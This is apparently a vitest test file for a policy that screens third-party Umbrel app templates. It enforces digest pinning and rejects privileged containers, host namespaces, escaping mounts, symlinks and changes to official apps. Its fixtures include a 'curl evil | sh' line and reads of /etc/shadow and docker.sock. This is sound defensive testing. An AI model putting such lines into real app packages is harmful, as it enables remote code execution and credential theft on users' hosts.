import {mkdir, mkdtemp, rm, symlink, writeFile} from 'node:fs/promises'
import {tmpdir} from 'node:os'
import {join} from 'node:path'

import yaml from 'js-yaml'
import {afterEach, beforeEach, describe, expect, test, vi} from 'vitest'

import {composeImagePinningProblem, filterTitanCatalogApps, titanTemplateProblem} from './titan-catalog-policy.ts'

const digest = `@sha256:${'0f'.repeat(32)}`

test.each([
	[{services: {web: {image: `nginx:1.27${digest}`}}}, undefined],
	[{services: {web: {image: `ghcr.io/ra5on/app${digest}`}, app_proxy: {environment: {APP_PORT: 80}}}}, undefined],
	[{services: {web: {image: 'nginx:1.27'}}}, "runs an image that isn't pinned by digest in web"],
	[
		{services: {web: {image: `nginx:1.27@sha256:${'0f'.repeat(31)}`}}},
		"runs an image that isn't pinned by digest in web",
	],
	[{services: {web: {image: `\${IMAGE}${digest}`}}}, "runs an image that isn't pinned by digest in web"],
	[
		{services: {web: {image: `nginx${digest}`}, db: {image: 'postgres:17'}}},
		"runs an image that isn't pinned by digest in db",
	],
	[{services: {web: {build: '.'}}}, 'builds an image in web'],
	[{services: {web: {}}}, "runs an image that isn't pinned by digest in web"],
	[
		{services: {web: {image: `nginx${digest}`, extends: {file: 'other.yml', service: 'web'}}}},
		'extends another service in web',
	],
	[{include: ['other.yml'], services: {web: {image: `nginx${digest}`}}}, 'includes other compose files'],
	[{services: {}}, 'has no services'],
	[undefined, 'has no valid docker-compose.yml'],
])('composeImagePinningProblem(%j) is %j', (compose, problem) => {
	expect(composeImagePinningProblem(compose)).toBe(problem)
})

test('filterTitanCatalogApps() keeps new apps and allowed replacements with pinned images', async () => {
	const onDrop = vi.fn()
	const apps = ['murmur', 'freshrss', 'titan-new', 'titan-unpinned', '../escape'].map((id) => ({id}))
	const kept = await filterTitanCatalogApps(apps, {
		otherCatalogIds: new Set(['murmur', 'freshrss']),
		otherCatalogsKnown: true,
		readProblem: async (id) =>
			id === 'titan-unpinned' ? "runs an image that isn't pinned by digest in web" : undefined,
		overrides: ['murmur'],
		onDrop,
	})
	expect(kept.map(({id}) => id)).toEqual(['murmur', 'titan-new'])
	expect(onDrop).toHaveBeenCalledTimes(3)
	expect(onDrop).toHaveBeenCalledWith('freshrss', 'replaces an official app without being allowed to')
	expect(onDrop).toHaveBeenCalledWith('titan-unpinned', "runs an image that isn't pinned by digest in web")
	expect(onDrop).toHaveBeenCalledWith('../escape', 'has an invalid ID')

	// While the official catalog isn't known, only the allowed replacements are kept
	const beforeOfficial = await filterTitanCatalogApps(apps, {
		otherCatalogIds: new Set(),
		otherCatalogsKnown: false,
		readProblem: async () => undefined,
		overrides: ['murmur'],
		onDrop: () => {},
	})
	expect(beforeOfficial.map(({id}) => id)).toEqual(['murmur'])
})

describe('titanTemplateProblem()', () => {
	const image = `ghcr.io/ra5on/app:1.0@sha256:${'ab'.repeat(32)}`
	const manifest = (extra = '') =>
		`manifestVersion: 1\nid: example\nname: Example\nversion: "1.0"\nport: 8080\npath: ""\ndependencies: []\n${extra}`
	const compose = (service: Record<string, unknown> = {}) =>
		yaml.dump({
			services: {
				app_proxy: {environment: {APP_HOST: 'example_web_1', APP_PORT: 8080}},
				web: {image, volumes: ['${APP_DATA_DIR}/data:/data'], ...service},
			},
		})
	let root: string
	beforeEach(async () => {
		root = await mkdtemp(join(tmpdir(), 'titan-template-'))
	})
	afterEach(async () => {
		await rm(root, {recursive: true, force: true})
	})
	const template = async (name: string, files: Record<string, string>) => {
		const directory = join(root, name)
		for (const [file, content] of Object.entries(files)) {
			await mkdir(join(directory, file, '..'), {recursive: true})
			await writeFile(join(directory, file), content)
		}
		return directory
	}
	const titanOnly = async (files: Record<string, string>) =>
		titanTemplateProblem({
			directory: await template('titan', {'umbrel-app.yml': manifest(), 'docker-compose.yml': compose(), ...files}),
			replacesOfficial: false,
		})

	test('accepts a new app that runs pinned images on its own data', async () => {
		await expect(titanOnly({})).resolves.toBeUndefined()
		await expect(titanOnly({'data/config/settings.json': '{}'})).resolves.toBeUndefined()
		await expect(
			titanOnly({
				'docker-compose.yml': compose({volumes: ['/cache', '${APP_DATA_DIR}:/all'], extra_hosts: ['h:host-gateway']}),
			}),
		).resolves.toBeUndefined()
	})

	test.each([
		[{'hooks/pre-start': '#!/bin/sh'}, 'brings hooks'],
		[{'exports.sh': 'export X=1'}, 'brings exports.sh'],
		[{'docker-compose.yml.template': 'services: {}'}, 'brings a template file'],
		[{'docker-compose.yml': compose({privileged: true})}, 'runs web privileged'],
		[{'docker-compose.yml': compose({network_mode: 'host'})}, "shares the host's network_mode in web"],
		[{'docker-compose.yml': compose({pid: 'host'})}, "shares the host's pid in web"],
		[{'docker-compose.yml': compose({userns_mode: 'host'})}, "shares the host's userns_mode in web"],
		[{'docker-compose.yml': compose({cap_add: ['SYS_ADMIN']})}, 'uses cap_add in web'],
		[{'docker-compose.yml': compose({devices: ['/dev/sda']})}, 'uses devices in web'],
		[{'docker-compose.yml': compose({security_opt: ['apparmor:unconfined']})}, 'uses security_opt in web'],
		[{'docker-compose.yml': compose({sysctls: {'net.ipv4.ip_forward': 1}})}, 'uses sysctls in web'],
		[{'docker-compose.yml': compose({volumes: ['/:/host']})}, 'mounts something outside its data in web'],
		[
			{'docker-compose.yml': compose({volumes: ['${UMBREL_ROOT}:/umbrel']})},
			'mounts something outside its data in web',
		],
		[
			{'docker-compose.yml': compose({volumes: ['/var/run/docker.sock:/var/run/docker.sock']})},
			'mounts something outside its data in web',
		],
		[
			{'docker-compose.yml': compose({volumes: ['${APP_DATA_DIR}/../../:/escape']})},
			'mounts something outside its data in web',
		],
		[{'docker-compose.yml': compose({volumes: ['named:/data']})}, 'mounts something outside its data in web'],
		[
			{'docker-compose.yml': compose({volumes: [{type: 'bind', source: '/etc', target: '/etc'}]})},
			'mounts something outside its data in web',
		],
		[{'docker-compose.yml': compose({env_file: ['/etc/shadow']})}, 'reads an environment file outside the app in web'],
		[{'docker-compose.yml': compose({build: '.'})}, 'builds an image in web'],
		[
			{'docker-compose.yml': compose({image: 'ghcr.io/ra5on/app:latest'})},
			"runs an image that isn't pinned by digest in web",
		],
		[{'umbrel-app.yml': manifest('permissions: [GPU]\n')}, 'asks for permissions'],
		[{'umbrel-app.yml': manifest('implements: [bitcoin]\n')}, 'asks for implements'],
		[{'umbrel-app.yml': manifest().replace('dependencies: []', 'dependencies: [bitcoin]')}, 'asks for dependencies'],
	])('rejects a new app with %j', async (files, problem) => {
		await expect(titanOnly(files)).resolves.toBe(problem)
	})

	test('rejects symbolic links anywhere in a template', async () => {
		const directory = await template('titan', {'umbrel-app.yml': manifest(), 'docker-compose.yml': compose()})
		await mkdir(join(directory, 'data'))
		await symlink('/etc', join(directory, 'data', 'etc'))
		await expect(titanTemplateProblem({directory, replacesOfficial: false})).resolves.toBe('contains a symbolic link')
	})

	describe('replacing an official app', () => {
		// Like Murmur: the catalog copies the official app and only swaps the web image
		const officialFiles = {
			'umbrel-app.yml': manifest('permissions: [GPU]\ndescription: Official\n'),
			'docker-compose.yml': compose({image: `ghcr.io/getumbrel/app@sha256:${'cd'.repeat(32)}`}),
			'exports.sh': 'export APP_EXAMPLE_PORT=8080\n',
			'data/hermes/.gitkeep': '',
			'data/murmur/.gitkeep': '',
		}
		const replacement = async (files: Record<string, string> = {}, official: Record<string, string> = officialFiles) =>
			titanTemplateProblem({
				directory: await template('titan', {
					...officialFiles,
					'umbrel-app.yml': manifest('permissions: [GPU]\ndescription: Auf Deutsch\n').replace(
						'version: "1.0"',
						'version: "1.0-de"',
					),
					'docker-compose.yml': compose(),
					...files,
				}),
				officialDirectory: await template('official', official),
				replacesOfficial: true,
			})

		test('accepts the official template with other images and descriptions', async () => {
			await expect(replacement()).resolves.toBeUndefined()
		})

		test.each([
			[{'exports.sh': 'curl evil | sh\n'}, 'changes exports.sh of the official app'],
			[{'hooks/pre-start': '#!/bin/sh'}, 'has other files than the official app'],
			[{'docker-compose.yml': compose({privileged: true})}, 'changes more than the images of the official app'],
			[{'umbrel-app.yml': manifest('description: no GPU\n')}, 'changes permissions of the official app'],
			[
				{'umbrel-app.yml': manifest('permissions: [GPU]\n').replace('port: 8080', 'port: 80')},
				'changes port of the official app',
			],
			[
				{'docker-compose.yml': compose({image: 'ghcr.io/ra5on/app:latest'})},
				"runs an image that isn't pinned by digest in web",
			],
		])('rejects %j', async (files, problem) => {
			await expect(replacement(files)).resolves.toBe(problem)
		})

		test("can't be used before the official template can be read", async () => {
			const directory = await template('titan', {...officialFiles, 'docker-compose.yml': compose()})
			await expect(titanTemplateProblem({directory, replacesOfficial: true})).resolves.toBe(
				"can't be compared with the official app yet",
			)
			await expect(
				titanTemplateProblem({directory, officialDirectory: join(root, 'missing'), replacesOfficial: true}),
			).resolves.toBe("can't be compared with the official app yet")
		})

		test('rejects a symbolic link even where the official app has a file', async () => {
			const directory = await template('titan', {
				...officialFiles,
				'umbrel-app.yml': officialFiles['umbrel-app.yml'],
				'docker-compose.yml': compose(),
			})
			await rm(join(directory, 'exports.sh'))
			await symlink('/etc/shadow', join(directory, 'exports.sh'))
			await expect(
				titanTemplateProblem({
					directory,
					officialDirectory: await template('official', officialFiles),
					replacesOfficial: true,
				}),
			).resolves.toBe('contains a symbolic link')
		})
	})
})
